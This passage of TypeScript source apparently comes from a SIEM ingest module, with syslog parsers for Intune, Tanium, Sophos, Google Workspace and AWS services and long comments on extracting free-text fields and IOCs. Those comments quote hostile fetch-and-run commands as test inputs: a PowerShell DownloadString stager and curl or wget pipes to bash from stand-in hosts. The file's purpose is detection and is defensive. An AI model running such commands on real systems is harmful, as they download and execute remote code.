  const deviceId = /device_id=(\S+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const compliance = /compliance=(\S+)/i.exec(line)?.[1] ?? "";
  const policy = _kvq(line, "policy") ?? "";
  const action = /action=(\S+)/i.exec(line)?.[1] ?? "";
  // An Intune `device_id` is an id — a GUID or a serial — and falling back to it
  // for `hostname` put `9001` in the asset column of the corpus record, where a
  // machine named 9001 then stood beside the real ones in every asset view and
  // host-keyed correlation. The id is not discarded: `host.id` is the ExNorm
  // field that means exactly "an agent id, a machine id", and it reads `host_id`.
  // Declining the fallback also lets the syslog-header backfill supply the
  // machine the line was actually emitted by, which this record names.
  const hostname = /hostname=(\S+)/i.exec(line)?.[1]
    ?? (/^[A-Za-z][A-Za-z0-9._-]{1,62}$/.test(deviceId) && !/^\d+$/.test(deviceId) ? deviceId : undefined);
  const isNonCompliant = /NonCompliant|Blocked|Failed|Unenrolled/i.test(compliance + action);
  return {
    timestamp: ts ?? new Date(),
    source: "microsoft-intune",
    level: isNonCompliant ? "warn" : "info",
    category: "endpoint",
    message: `Intune device ${deviceId} compliance=${compliance} policy=${policy} action=${action}`,
    user: safeUser(user),
    hostname,
    ...(deviceId && deviceId !== hostname ? { fields: { host_id: deviceId } } : {}),
    action: action || compliance,
    rawLine: line,
    parserUsed: "parseMSIntuneSyslog",
  };
}

// Microsoft Defender for Cloud (MDFC) syslog
//   defender-for-cloud: alert_id=ALT123 severity=High threat=BruteForce resource=/subscriptions/... recommendation=EnableMFA
export function parseMSDefenderForCloudSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:defender.*cloud|azure.*defender|ASC\b|MDFC)\b/i.test(line)) return null;
  if (!/\b(?:alert_id=|recommendation=|threat=|resource=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const alertId = /alert_id=(\S+)/i.exec(line)?.[1] ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const threat = /threat=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const resource = _kvq(line, "resource") ?? "";
  const recommendation = /recommendation=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const lvl = /Critical|High/i.test(severity) ? "error" : /Medium/i.test(severity) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "microsoft-defender-cloud",
    level: lvl,
    category: "threat",
    message: `MDFC alert ${alertId} severity=${severity} threat=${threat} resource=${resource} recommendation=${recommendation}`,
    action: threat || alertId,
    rawLine: line,
    parserUsed: "parseMSDefenderForCloudSyslog",
  };
}

// SentinelOne Ranger IoT Discovery syslog
//   sentinelone-ranger: device_ip=10.1.2.3 mac=aa:bb:cc device_type=Printer risk=high open_ports=80,443 os=EmbeddedLinux
export function parseSentinelOneRangerSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:sentinelone.*ranger|ranger.*sentinelone|s1.*ranger)\b/i.test(line)) return null;
  if (!/\b(?:device_ip=|mac=|device_type=|risk=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const ip = /device_ip=([\d.a-f:]+)/i.exec(line)?.[1] ?? "";
  const mac = /mac=([\da-f:]+)/i.exec(line)?.[1] ?? "";
  const deviceType = /device_type=(\S+)/i.exec(line)?.[1] ?? "";
  const risk = /risk=(\w+)/i.exec(line)?.[1] ?? "unknown";
  const ports = /open_ports=([\d,]+)/i.exec(line)?.[1] ?? "";
  const os = /os=(\S+)/i.exec(line)?.[1] ?? "";
  const lvl = /high|critical/i.test(risk) ? "warn" : "info";
  return {
    timestamp: ts ?? new Date(),
    source: "sentinelone-ranger",
    level: lvl,
    category: "network",
    // Same template, same defect as the JSON sibling.
    message: [`Ranger IoT discovery ${deviceType}`.trim(),
              mac ? `mac=${mac}` : "",
              risk ? `risk=${risk}` : "",
              ports ? `ports=${ports}` : "",
              os ? `os=${os}` : ""].filter(Boolean).join(" "),
    sourceIp: safeIp(ip),
    action: `risk=${risk}`,
    rawLine: line,
    parserUsed: "parseSentinelOneRangerSyslog",
  };
}

// Tanium Threat Response syslog
//   tanium: computer=WORKSTATION01 threat_name=Mimikatz severity=critical process=lsass.exe action=killed intel_id=TAN-42
export function parseTaniumThreatSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\btanium\b/i.test(line)) return null;
  if (!/\b(?:threat_name=|intel_id=|computer=)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const computer = /computer=(\S+)/i.exec(line)?.[1] ?? "";
  const threat = /threat_name=([^\s,]+)/i.exec(line)?.[1] ?? "";
  const severity = /severity=(\w+)/i.exec(line)?.[1] ?? "medium";
  const process = _kvq(line, "process") ?? "";
  const action = /action=(\S+)/i.exec(line)?.[1] ?? "";
  const intelId = /intel_id=(\S+)/i.exec(line)?.[1] ?? "";
  const lvl = /critical|high/i.test(severity) ? "error" : "warn";
  return {
    timestamp: ts ?? new Date(),
    source: "tanium-threat-response",
    level: lvl,
    category: "threat",
    message: [`Tanium threat ${threat}`.trim(),
              computer ? `on ${computer}` : "",
              severity ? `severity=${severity}` : "",
              process ? `process=${process}` : "",
              action ? `action=${action}` : "",
              intelId ? `intel=${intelId}` : ""].filter(Boolean).join(" "),
    hostname: computer,
    action,
    rawLine: line,
    parserUsed: "parseTaniumThreatSyslog",
  };
}

// Sophos Intercept X syslog
//   sophos: device=LAPTOP01 user=bob type=ransomware file=C:\Users\bob\doc.docx action=blocked sha256=abc123
export function parseSophosInterceptXSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\bsophos\b/i.test(line)) return null;
  if (!/\b(?:type=ransomware|type=malware|type=exploit|type=pua|type=web)\b/i.test(line)) return null;
  const ts = extractTimestamp(line);
  const device = /device=(\S+)/i.exec(line)?.[1] ?? "";
  const user = /user=(\S+)/i.exec(line)?.[1] ?? "";
  const threatType = /type=(\S+)/i.exec(line)?.[1] ?? "";
  const file = _kvq(line, "file") ?? "";
  const action = /action=(\S+)/i.exec(line)?.[1] ?? "";
  const sha256 = /sha256=([0-9a-f]+)/i.exec(line)?.[1] ?? "";
  const lvl = /ransomware|exploit/i.test(threatType) ? "error" : "warn";
  return {
    timestamp: ts ?? new Date(),
    source: "sophos-intercept-x",
    level: lvl,
    category: "threat",
    // A TRUNCATED HASH IS NOT A HASH. It matches no IOC list, no threat-intel
    // lookup and no rule — "Known Malware Hash Executed" requires
    // [a-f0-9]{32,64} — and it is worse than an absent one because it looks
    // present. The full digest goes in the searchable text.
    message: `Sophos ${threatType} detected on ${device} file=${file} action=${action} sha256=${sha256}`,
    user: safeUser(user),
    hostname: device,
    action,
    rawLine: line,
    parserUsed: "parseSophosInterceptXSyslog",
  };
}

// ── Batch 46 — Google Workspace Audit, GCP Services, Additional Endpoint Parsers ──────────────

// Google Workspace Admin Audit syslog
//   google-workspace-admin: actor=admin@corp.com event_type=CREATE_USER target_user=new@corp.com domain=corp.com
export function parseGoogleWorkspaceAdminSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:google.workspace.*admin|gsuite.*admin|workspace.*admin.*audit)\b/i.test(line)) return null;
  const actor = line.match(/\bactor=([^\s,;]+)/i)?.[1];
  const evtType = line.match(/\bevent(?:_type)?=([^\s,;]+)/i)?.[1];
  const targetUser = line.match(/\btarget(?:_user)?=([^\s,;]+)/i)?.[1];
  const domain = line.match(/\bdomain=([^\s,;]+)/i)?.[1];
  if (!actor && !evtType) return null;
  const isRisky = /delete|suspend|revoke|admin.*grant|privilege|external/i.test(evtType ?? "");
  return {
    timestamp: new Date(),
    source: "google-workspace-admin",
    level: isRisky ? "warn" : "info",
    category: "account_management",
    message: `GW Admin: ${evtType ?? "event"} actor=${actor ?? "?"} target=${targetUser ?? "?"} domain=${domain ?? "?"}`,
    user: safeUser(actor),
    rawLine: line,
    parserUsed: "parseGoogleWorkspaceAdminSyslog",
  };
}

// Google Workspace Login Audit syslog
//   google-workspace-login: event_type=login_success|login_failure user=alice@corp.com ip=1.2.3.4 country=US
export function parseGoogleWorkspaceLoginSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:google.workspace.*login|gsuite.*login|workspace.*login.*audit)\b/i.test(line)) return null;
  const evtType = line.match(/\bevent(?:_type)?=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  const ip = line.match(/\bip=([^\s,;]+)/i)?.[1];
  const country = line.match(/\bcountry=([^\s,;]+)/i)?.[1];
  const isSuspicious = line.match(/\bis_suspicious=([^\s,;]+)/i)?.[1];
  if (!evtType && !user) return null;
  const isFail = /fail|blocked|suspicious/i.test(evtType ?? isSuspicious ?? "");
  return {
    timestamp: new Date(),
    source: "google-workspace-login",
    level: isFail ? "warn" : "info",
    category: "authentication",
    message: `GW Login: ${evtType ?? "login"} user=${user ?? "?"} from=${ip ?? "?"} country=${country ?? "?"}${isSuspicious === "true" ? " [SUSPICIOUS]" : ""}`,
    user: safeUser(user),
    sourceIp: safeIp(ip),
    rawLine: line,
    parserUsed: "parseGoogleWorkspaceLoginSyslog",
  };
}

// Google Workspace Token / OAuth Audit syslog
//   google-workspace-token: event_type=authorize|revoke client_id=... scope=... actor=... app_name=...
export function parseGoogleWorkspaceTokenSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:google.workspace.*token|gsuite.*oauth|workspace.*token.*audit)\b/i.test(line)) return null;
  const evtType = line.match(/\bevent(?:_type)?=([^\s,;]+)/i)?.[1];
  const clientId = line.match(/\bclient(?:_id)?=([^\s,;]+)/i)?.[1];
  const scope = line.match(/\bscope=([^\s,;]+)/i)?.[1];
  const actor = line.match(/\bactor=([^\s,;]+)/i)?.[1];
  const appName = line.match(/\bapp(?:_name)?=([^\s,;]+)/i)?.[1];
  if (!evtType && !clientId) return null;
  const isRisky = /authorize|grant/i.test(evtType ?? "");
  return {
    timestamp: new Date(),
    source: "google-workspace-token",
    level: isRisky ? "warn" : "info",
    category: "authentication",
    message: `GW Token: ${evtType ?? "event"} app=${appName ?? clientId ?? "?"} actor=${actor ?? "?"} scope=${scope ?? "?"}`,
    user: safeUser(actor),
    rawLine: line,
    parserUsed: "parseGoogleWorkspaceTokenSyslog",
  };
}

// ── Batch 45 — AWS Security Services: Detective, Shield, SSM, Route53, Organizations ─────────

// AWS Detective finding syslog
//   aws-detective: finding_type=... severity=... entity_arn=... account_id=... description=...
export function parseAWSDetectiveSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\baws.detective\b/i.test(line)) return null;
  const findingType = line.match(/\bfinding(?:_type)?=([^\s,;]+)/i)?.[1];
  const severity = line.match(/\bseverity=([^\s,;]+)/i)?.[1];
  const entityArn = line.match(/\bentity(?:_arn)?=([^\s,;]+)/i)?.[1];
  const accountId = line.match(/\baccount(?:_id)?=([^\s,;]+)/i)?.[1];
  if (!findingType && !entityArn) return null;
  const sevMap: Record<string, "error" | "warn" | "info"> = {
    critical: "error", high: "error", medium: "warn", low: "info", informational: "info",
  };
  return {
    timestamp: new Date(),
    source: "aws-detective",
    level: sevMap[String(severity ?? "").toLowerCase()] ?? "warn",
    category: "cloud_security",
    message: `AWS Detective: ${findingType ?? "finding"} severity=${severity ?? "?"} entity=${entityArn ?? "?"} account=${accountId ?? "?"}`,
    rawLine: line,
    parserUsed: "parseAWSDetectiveSyslog",
  };
}

// AWS Shield Advanced syslog
//   aws-shield: attack_type=... vector=... bps=... pps=... resource_arn=... action=...
export function parseAWSShieldSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\baws.shield\b/i.test(line)) return null;
  const attackType = line.match(/\battack(?:_type)?=([^\s,;]+)/i)?.[1];
  const vector = line.match(/\bvector=([^\s,;]+)/i)?.[1];
  const bps = line.match(/\bbps=([^\s,;]+)/i)?.[1];
  const resource = line.match(/\bresource(?:_arn)?=([^\s,;]+)/i)?.[1];
  if (!attackType && !vector) return null;
  return {
    timestamp: new Date(),
    source: "aws-shield",
    level: "error",
    category: "network",
    message: `AWS Shield: ${attackType ?? "DDoS"} attack vector=${vector ?? "?"} bps=${bps ?? "?"} resource=${resource ?? "?"}`,
    rawLine: line,
    parserUsed: "parseAWSShieldSyslog",
  };
}

// ── Free-text key=value values: where does the value actually END? ───────────
//
// Three parsers in this file read a FREE-TEXT value out of the middle of a
// key=value line — a PowerShell 4104 ScriptBlockText, an SCM 7045
// ImagePath/ServiceFileName (which is a command line, not a bare path), and an
// SSM Session Manager `command=`. All three used to terminate the value at the
// first `;`, which is wrong: `;` is a statement separator INSIDE the value, not
// a field delimiter. Verified on the tree as it stood before that fix:
//
//   ScriptBlockText=$ErrorActionPreference='SilentlyContinue'; IEX (New-Object
//     Net.WebClient).DownloadString('http://203.0.113.5/payload.ps1') UserName=CORP\jdoe
//       -> scriptText = "$ErrorActionPreference='SilentlyContinue'"  (41 of 122 chars)
//       -> iocs = undefined, fields.scriptBlock = the prologue, level = warn
//
// Everything after the first statement was dropped, so: the download URL never
// reached the IOC sweep (no indicator at all on a textbook stager); the
// `fields.scriptBlock` a full-script rule keys on held the prologue instead of
// the payload, so such a rule MISSES silently rather than visibly having no
// field; and `isSuspicious` — which reads the same truncated text — saw nothing
// to flag, so the record was filed at level `warn` instead of `error`. A
// leading `$ErrorActionPreference='SilentlyContinue';` is how stagers are
// written, so this was the common case. Same defect on the SSM `command=`
// (`sudo bash -c 'cd /tmp; curl -sSL http://evil.example.com/p.sh | bash'` kept
// only `sudo bash -c 'cd /tmp`) and on 7045 ImagePath. `&&` happened to survive,
// which is why an `&&` example read as if the field were whole.
//
// A value ends where the NEXT KEY begins — and the hard part is telling a key
// apart from an `=` sign that merely occurs inside the value. Two independent
// rules are applied, and BOTH are load-bearing.
//
// RULE 1 — the candidate key name comes from a NAMED list, not a generic
// `\s+[A-Z]\w*=`. These values are quoted shell and markup, and markup's own
// attribute names look exactly like sibling fields. Measured on this tree over
// real 4698 TaskContent blobs (captured value shown truncated):
//
//   generic key, NO anchor — the shape RULE 2 replaces
//     <?xml version="1.0" …?><Task version="1.2" …>…  ->  "<?xml"
//     <Task version="1.2"><Actions>…                  ->  "<Task"
//   generic `[A-Z]\w*=` WITH the anchor of RULE 2
//     <Task><Actions Context="Author"><Exec>…         ->  "<Task><Actions"
//     <Task><Principals><Principal Id="Author">…      ->  "<Task><Principals><Principal"
//   the named list below, with the anchor: every one of those blobs whole
//
// The anchor alone does not cover this because a task XML blob is often
// whitespace-free end to end — one of the two 4698 corpus fixtures is — and a
// whitespace-free remainder satisfies any well-formed-tail test. So the list
// carries no markup attribute name: `version`, `xmlns`, `encoding`, `id` and
// `Context` are all absent, and so is bare `Version`, even though NXLog does
// emit a `Version=` System field. `EngineVersion`/`HostVersion` still terminate.
//
// RULE 2 — the candidate must be ANCHORED to the record's field grammar. A
// named list ALONE is not the safe direction, which is what an earlier revision
// of this comment claimed. Its key names are ordinary words (`user`, `target`,
// `status`, `region`, `Task`, `Path`, `Domain`, `User`), and a LISTED name
// occurring inside free text is a too-eager terminator that drops evidence in
// exactly the way the `;` bug did. Measured on the version these two rules
// replace, all through parseLogLine:
//
//   command=sudo env USER=root /bin/bash -c "curl … http://evil.example.com/p.sh"
//        -> commandLine "sudo env",  iocs undefined
//   command=export REGION=us-east-1 && curl … http://evil.example.com/p.sh
//        -> commandLine "export",    iocs undefined
//   ScriptBlockText=schtasks /create /tn Task=Upd /tr http://203.0.113.5/a.ps1 …
//        -> scriptBlock "schtasks /create /tn",  iocs undefined
//   ScriptBlockText=Start-Process @{ Path='C:\Windows\System32\cmd.exe' } …
//        -> scriptBlock "Start-Process @{"
//
// So a candidate is accepted only when EVERYTHING from it to the end of the
// line parses as the tail of a key=value record: a run of `Key=value` pairs
// whose keys are all in the list and whose values contain no whitespace
// (`_kvTailStarts` below). That is the transport's actual grammar — a shipper
// emits its remaining fields and stops; it does not go back to free prose. A
// `KEY=` sitting in the middle of a command line is followed by more command
// line, so it fails the test, while the `UserName=CORP\jdoe` a 4104 really ends
// with passes it.
//
// The whitespace-free value requirement in that test is what makes it work, and
// it must not be relaxed. Measured on this tree: allow just the FINAL pair's
// value to contain spaces, and `command=docker run -e user=root -v /:/host
// alpine sh -c 'wget http://198.51.100.9/x.sh'` collapses to `docker run -e`
// and `command=kubectl exec pod -- env user=root wget http://198.51.100.4/i.sh`
// to `kubectl exec pod -- env` — the IOC is destroyed again. The price is
// over-capture whenever a genuine trailing field has a spaced value
// (`AccountName=NT AUTHORITY\SYSTEM`, `Message=Creating Scriptblock text`): the
// value swallows it. That direction is cosmetic — every consumer is
// length-bounded (500/2000 chars) and the extra text is really on the line, so
// no indicator is invented — where the other direction destroys evidence.
//
// Boundary key names are matched CASE-SENSITIVELY. Windows shippers spell their
// fields `UserName`/`SubjectUserName`/`ImagePath`/`AccountName` and the SSM
// syslog rendering spells its own `session_id`/`target`/`user`/`status`, while
// shell environment assignments are conventionally upper-case (`USER=`,
// `REGION=`, `URL=`). Tightening the match can only remove candidates, which
// can only move the cut later, which is the direction that keeps evidence. The
// EMPTY-VALUE guard at the bottom of `_kvFreeText` stays case-INSENSITIVE for
// the mirror reason: firing it too often returns `undefined`, and a missing
// field beats a fabricated one.
//
// The separator is `\s{1,8}`, NOT `\s+`, and the bound is load-bearing. This
// runs on the ingest hot path over attacker-authored text, and with `\s+` the
// engine backtracks the whitespace run against every alternative at every
// offset inside that run, so one long run of spaces costs O(run² × branches).
// Measured on THIS tree, one whole `parseWindowsPowerShellEvent` call on a 4104
// whose script block is padded with N spaces before a non-key token, with the
// real 37-branch Windows list below:
//
//   N          1000    2000    4000    8000   16000
//   \s+        1.40    5.15   20.03   81.12  315.60 ms   (quadratic)
//   \s{1,8}    0.12    0.13    0.27    0.52    1.02 ms   (linear)
//
// 16 000 is inside parseLogLine's 16 KB line budget, so `\s+` would let one
// padded line stall the single-threaded ingest loop for a third of a second.
// A bounded quantifier caps the retries per position at 8; 8 covers any
// column-aligned rendering these shippers produce.
//
// Stump Industries, LLC
const _WIN_KV_NEXT_FIELD =
  String.raw`(?:EventID|EventRecordID|EventType|EventTime|Channel|Category|Keywords|Level|Opcode|Task|RecordNumber|Severity(?:Value)?|SourceName|Provider(?:Name|Guid)|Computer(?:Name)?|Hostname|TimeCreated|ProcessID|ThreadID|Domain|Message(?:Number|Total)?|ScriptBlock(?:Id|Text)|Path|ScriptName|User(?:Name|Id|ID)?|Host(?:Name|Application|Version|Id)|EngineVersion|RunspaceId|PipelineId|Command(?:Name|Type|Path|Line)?|Service(?:Name|FileName|Type|StartType|Account)|StartType|ImagePath|AccountName|Task(?:Name|Content)|Subject(?:UserName|UserSid|DomainName|LogonId)|Target(?:UserName|DomainName))`;
const _SSM_NEXT_FIELD =
  String.raw`(?:session(?:_id)?|target|instance(?:_id)?|user|status|outcome|started?|ended?|duration|region|account(?:_id)?|document(?:_name)?|command)`;

const _ONE_WS = /\s/;
// One compiled set per distinct key list — there are two — instead of rebuilding
// them on every parsed line.
const _kvRegexCache = new Map<string, { boundary: RegExp; segment: RegExp; head: RegExp }>();
function _kvRegexes(nextKeys: string) {
  let r = _kvRegexCache.get(nextKeys);
  if (!r) {
    r = {
      // Candidate boundary: a bounded whitespace run followed by a listed key.
      boundary: new RegExp(`\\s{1,8}(?:${nextKeys})=`, "g"),
      // One field of the record tail: a listed key, a whitespace-free value, and
      // nothing but the run of whitespace that introduces the next candidate.
      segment: new RegExp(`^(?:${nextKeys})=\\S*\\s*$`),
      head: new RegExp(`^(?:${nextKeys})=`, "i"),
    };
    _kvRegexCache.set(nextKeys, r);
  }
  return r;
}

// Index in `rest` of the whitespace introducing the earliest candidate key from
// which the remainder of the line is a well-formed key=value tail, or -1 when
// there is none. Cost is linear in `rest`: one bounded scan for candidates, then
// one segment test per candidate over a partition of the same string, evaluated
// right to left so each test is O(segment) and never re-reads the tail.
function _kvTailStarts(rest: string, nextKeys: string): number {
  const { boundary, segment } = _kvRegexes(nextKeys);
  boundary.lastIndex = 0;
  const wsAt: number[] = [];
  const keyAt: number[] = [];
  for (let m = boundary.exec(rest); m; m = boundary.exec(rest)) {
    let ws = 0;
    while (ws < m[0].length && _ONE_WS.test(m[0][ws])) ws++;
    wsAt.push(m.index);
    keyAt.push(m.index + ws);
  }
  let tailOk = true;
  let first = -1;
  for (let i = wsAt.length - 1; i >= 0; i--) {
    const end = i + 1 < wsAt.length ? wsAt[i + 1] : rest.length;
    tailOk = tailOk && segment.test(rest.slice(keyAt[i], end));
    first = tailOk ? wsAt[i] : first;
    if (!tailOk) break;
  }
  return first;
}

// The SCORING text: the value truncated at the FIRST listed-key boundary,
// whatever the tail looks like. `_kvTailStarts` validates the whole remainder
// and returns -1 when any trailing field has a spaced value — so the capture
// then swallows the rest of the line. That is tolerable for a stored field
// (the text really is on the line, and rawLine has it either way) but NOT for
// anything that decides severity.
//
// `HostApplication` is in the Windows boundary list, yet PowerShell's
// HostApplication value is ALWAYS a full command line with spaces, so the
// whole-tail validation can never accept it and the capture always runs to end
// of line. `isSuspicious` then reads the host command line instead of the
// script, and `-ExecutionPolicy Bypass -NonInteractive` — the host command line
// of essentially every scheduled PowerShell job on Windows — matches the
// `bypass` marker. Measured across 9 real trailing-field tails x 4 scripts:
// 3 of 36 were escalated to `error` that should have been `warn` or `info`,
// including a plain `Get-Service -Name Spooler`. That is a false-positive
// storm across an entire estate, generated by the parser rather than by
// anything the endpoint did.
//
// Truncating at the first boundary can only UNDER-read the script, which costs
// at most a level on a block whose suspicious marker sits past a field-shaped
// token. Over-reading manufactures `error` on benign telemetry. For a severity
// input the asymmetry is not close.
function _kvScoringText(v: string | undefined, nextKeys: string): string {
  if (!v) return "";
  const { boundary } = _kvRegexes(nextKeys);
  boundary.lastIndex = 0;
  const m = boundary.exec(v);
  return (m ? v.slice(0, m.index) : v).trim();
}

function _kvFreeText(line: string, keyPattern: string, nextKeys: string): string | undefined {
  const open = line.match(new RegExp(`${keyPattern}(?<sep>[=:\\s]+)`, "i"));
  if (!open || open.index === undefined) return undefined;
  const rest = line.slice(open.index + open[0].length);
  const cut = _kvTailStarts(rest, nextKeys);
  // A trailing `,` or `;` left over when the next key was comma-separated
  // belongs to the line, not to the value.
  const v = (cut < 0 ? rest : rest.slice(0, cut)).trim().replace(/[,;]$/, "").trim();
  if (!v) return undefined;
  // `[=:\s]+` is greedy, so on an EMPTY value (`ScriptBlockText= UserName=jdoe`)
  // it swallows the separating space and the capture starts on the NEXT key —
  // where the `\s{1,8}` boundary cannot fire, because there is no whitespace in
  // front of it any more. Without this guard the parser reports `UserName=jdoe`
  // as the script block: a fabricated value in the field a full-script rule
  // reads, which is worse than the empty field the truncating version produced.
  //
  // The guard is conditioned on the separator having CONTAINED that whitespace,
  // because otherwise it is the same too-eager terminator as the boundary list,
  // just at offset 0 of the value. `command=USER=root sudo curl …http://…` and
  // `command=REGION=eu-west-1 make deploy` are ordinary shell, and an
  // unconditional guard threw the whole value — command line and URL — away.
  // A separator of exactly `=` or `:` is a value that begins with an
  // assignment; only a separator that swallowed whitespace can be an empty
  // field followed by the next key.
  if (_ONE_WS.test(open.groups?.sep ?? "") && _kvRegexes(nextKeys).head.test(v)) return undefined;
  return v;
}

// ── Bounding the IOC sweep over attacker-authored text ──────────────────────
//
// These three values are written by whoever wrote the log line — a script block
// is literally whatever the adversary chose to run — so the sweep over them is
// sized by the attacker. `_extractIOCsFromMessage` in server/parsers/common.ts is
// LINEAR on this tree: it keeps a `hashSuffix` Set instead of re-spreading one,
// makes a single `/g` JA3 pass, and stops at `_IOC_MAX` = 32 indicators.
// Measured here, 30 warm iterations, hash-dense text (the worst shape for it),
// spread over four runs:
//
//   _extractIOCsFromMessage(  132 B)   0.011 - 0.018 ms
//   _extractIOCsFromMessage( 4096 B)   0.202 - 0.222 ms
//   _extractIOCsFromMessage(16367 B)   0.847 - 0.991 ms
//
// An earlier revision capped this at 4096 B, justified by a 12.53 ms figure for
// the 16 KB case. That number was measured against a superlinear version of the
// extractor that no longer exists; on this tree the cap buys ~0.7 ms out of the
// 3.8 - 4.3 ms a 16 KB hash-dense 4104 costs end to end through parseLogLine.
// And it was not free: an ORDINARY >4 KB script block with its URL past 4096 —
// well inside parseLogLine's `_MAX_PARSE_BYTES` = 16 KB, and the normal shape of
// minified or obfuscated PowerShell — yielded no indicator at all. Sub-millisecond
// is not worth a silent miss, so the bound is now the line budget itself and
// every URL parseLogLine can hand these parsers is swept.
//
// It stays a bound rather than being deleted because these parsers are exported:
// a direct caller (a re-parse, a unit test, a future batch path) is not behind
// parseLogLine's 16 KB line cut, and an unbounded blob must not reach the sweep.
// On the parseLogLine path the value is always a substring of an already-capped
// line, so this returns it unchanged.
//
// The CUT POINT matters as much as the cap. Slicing mid-token would publish
// `url:http://203.0....` as an indicator — a host that does not exist — which is
// the exact fabrication this area was fixed for, so cut only at a character that
// can appear in neither a URL (`_IOC_URL`'s own excluded set) nor a hex hash. If
// the window contains no such character the value is one unsplittable blob;
// leave it out of the sweep rather than emit a truncated indicator, because a
// fabricated IOC is worse than a missing one.
const _IOC_SWEEP_MAX = 16384;
function _iocSweepText(value: string): string {
  if (value.length <= _IOC_SWEEP_MAX) return value;
  // Greedy prefix up to the LAST safe cut character inside the window.
  const cut = value.slice(0, _IOC_SWEEP_MAX).match(/^[\s\S]*[\s"'<>{}|\\^`]/)?.[0];
  return cut ? cut.slice(0, -1) : "";
}

// AWS Systems Manager (SSM) Session Manager syslog
//   aws-ssm: session_id=... target=... user=... started=... command=...
export function parseAWSSSMSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:aws.ssm|systems.manager|ssm.session)\b/i.test(line)) return null;
  const sessionId = line.match(/\bsession(?:_id)?=([^\s,;]+)/i)?.[1];
  const target = line.match(/\btarget=([^\s,;]+)/i)?.[1];
  const user = line.match(/\buser=([^\s,;]+)/i)?.[1];
  // See _kvFreeText above: terminating at the first `;` kept only
  // `sudo bash -c 'cd /tmp` out of `sudo bash -c 'cd /tmp; curl -sSL
  // http://evil.example.com/p.sh | bash'`, so both the IOC and the command line
  // were lost whenever the operator chained with `;` instead of `&&`.
  const command = _kvFreeText(line, String.raw`\bcommand`, _SSM_NEXT_FIELD);
  const status = line.match(/\bstatus=([^\s,;]+)/i)?.[1];
  if (!sessionId && !target) return null;
  // Same defect as the PowerShell 4104 script block below: the 60-character cut
  // is display, but parseLogLine's IOC sweep reads `message`, so a Session
  // Manager command `sudo bash -c 'cd /tmp && curl -sSL http://evil.example.com/p.sh …'`
  // emitted `url:http://evil.example.com/s` — a host that does not exist. And
  // unlike the F5/Imperva URI fields, `command=` is in none of
  // _extractDetectionFields' key lists, so the truncated copy in `message` was
  // the ONLY structured place this command survived. Sweep the untruncated
  // rendering; `iocs` being set makes parseLogLine skip its message sweep.
  const ssmHeader = `AWS SSM: session=${sessionId ?? "?"} target=${target ?? "?"} user=${user ?? "?"} status=${status ?? "?"}`;
  const ssmIocs = _extractIOCsFromMessage(command ? `${ssmHeader} cmd=${_iocSweepText(command)}` : ssmHeader);
  return {
    timestamp: new Date(),
    source: "aws-ssm",
    level: "warn",
    category: "endpoint",
    message: `${ssmHeader}${command ? " cmd=" + command.slice(0, 60) : ""}`,
    user: safeUser(user),
    iocs: ssmIocs,
    // A Session Manager command IS a command line, and nothing else lifts it —
    // so the LOLBin / living-off-the-land rules that key on commandLine saw
    // nothing at all for interactive SSM sessions. Bounded at 500 to match the
    // shared extractor's own ceiling for this key (_extractDetectionFields).
    ...(command ? { fields: { commandLine: command.slice(0, 500) } } : {}),
    rawLine: line,
    parserUsed: "parseAWSSSMSyslog",
  };
}

// AWS Route53 Resolver DNS query log syslog
//   aws-route53: query_name=... query_type=A src_ip=... answer=... vpc_id=...
export function parseAWSRoute53ResolverSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:aws.route53|route53.*resolver|r53.resolver)\b/i.test(line)) return null;
  const queryName = line.match(/\bquery(?:_name)?=([^\s,;]+)/i)?.[1];
  const queryType = line.match(/\bquery(?:_type)?=([^\s,;]+)/i)?.[1];
  const srcIp = line.match(/\bsrc(?:_ip)?=([^\s,;]+)/i)?.[1];
  const answer = line.match(/\banswer=([^\s,;]+)/i)?.[1];
  const vpcId = line.match(/\bvpc(?:_id)?=([^\s,;]+)/i)?.[1];
  if (!queryName && !srcIp) return null;
  const isSuspicious = /\.onion$|\.bit$|\d{1,3}-\d{1,3}-\d{1,3}-\d{1,3}|tunneling|dga/i.test(queryName ?? "");
  return {
    timestamp: new Date(),
    source: "aws-route53-resolver",
    level: isSuspicious ? "warn" : "info",
    category: "network",
    message: `AWS Route53 Resolver: DNS ${queryType ?? "query"} for ${queryName ?? "?"} from=${srcIp ?? "?"} answer=${answer ?? "?"} vpc=${vpcId ?? "?"}`,
    sourceIp: safeIp(srcIp),
    rawLine: line,
    parserUsed: "parseAWSRoute53ResolverSyslog",
  };
}

// ── Batch 44 — Microsoft 365, Azure AD PIM, Azure Services, Exchange Online ──────────────

// Exchange Online transport/mail flow rule syslog
//   Exchange: event_type=MessageBlocked sender=... recipient=... subject=... rule_name=... action=...
export function parseExchangeOnlineSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/\b(?:exchange.*online|exchange.*transport|ExchangeOnline)\b/i.test(line)) return null;
  const evtType = line.match(/\bevent(?:_type)?=([^\s,;]+)/i)?.[1];
  const sender = line.match(/\bsender=([^\s,;]+)/i)?.[1];
